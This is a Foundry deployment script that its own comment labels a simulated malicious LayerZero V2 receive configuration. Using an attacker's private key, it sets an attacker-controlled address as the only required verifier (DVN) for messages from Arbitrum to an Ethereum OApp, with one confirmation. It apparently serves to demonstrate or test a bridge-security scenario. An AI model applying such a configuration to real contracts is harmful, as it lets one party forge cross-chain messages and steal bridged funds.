// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "forge-std/Script.sol";
import {ILayerZeroEndpointV2} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/ILayerZeroEndpointV2.sol";
import {SetConfigParam} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/IMessageLibManager.sol";
import {UlnConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/uln/UlnBase.sol";

/// @title LayerZero Receive Configuration Script (Mainnet (B) ← Arbitrum (A))
/// @dev This script configures the receiving end on Ethereum with messages coming from Arbitrum
/// @notice Defines and applies ULN (DVN) config for inbound message verification on Chain B for messages received from Chain A via LayerZero Endpoint V2.
/// @notice This simulates a MALICIOUS configuration:
contract SetReceiveConfig is Script {
    uint32 constant RECEIVE_CONFIG_TYPE = 2;
    address[] public optionalDVN;
    address[] public requiredDVNs;

    function run() external {
        address endpoint = vm.envAddress("ENDPOINT_ADDRESS"); // Chain B Endpoint
        address oapp = vm.envAddress("OFT_ADDRESS_MAINNET"); // OApp on Chain B
        uint32 eid = uint32(vm.envUint("CHAIN2_EID")); // Endpoint ID for Chain A
        address receiveLib = vm.envAddress("RECEIVE_LIB_ADDRESS_MAINNET"); // ReceiveLib for B ← A
        address attacker = vm.envAddress("ATTACKER");

        requiredDVNs.push(attacker);

        /// @notice UlnConfig controls verification threshold for incoming messages from A to B
        /// @notice Receive config enforces these settings have been applied to the DVNs for messages received from A
        /// @dev 0 values will be interpretted as defaults, so to apply NIL settings, use:
        /// @dev uint8 internal constant NIL_DVN_COUNT = type(uint8).max;
        /// @dev uint64 internal constant NIL_CONFIRMATIONS = type(uint64).max;
        UlnConfig memory uln = UlnConfig({
            confirmations: 1, // minimum block confirmations required on A before sending to B
            requiredDVNCount: 1, // number of DVNs required
            optionalDVNCount: type(uint8).max, // optional DVNs count, uint8
            optionalDVNThreshold: 0, // optional DVN threshold
            requiredDVNs: requiredDVNs, // sorted list of required DVN addresses
            optionalDVNs: optionalDVN // sorted list of optional DVNs
        });

        bytes memory encodedUln = abi.encode(uln);

        SetConfigParam[] memory params = new SetConfigParam[](1);
        params[0] = SetConfigParam(eid, RECEIVE_CONFIG_TYPE, encodedUln);

        uint256 privateKey = vm.envUint("PRIVATE_KEY_ATTACKER");

        vm.startBroadcast(privateKey);
        ILayerZeroEndpointV2(endpoint).setConfig(oapp, receiveLib, params); // Set config for messages received on B from A
        vm.stopBroadcast();
    }
}
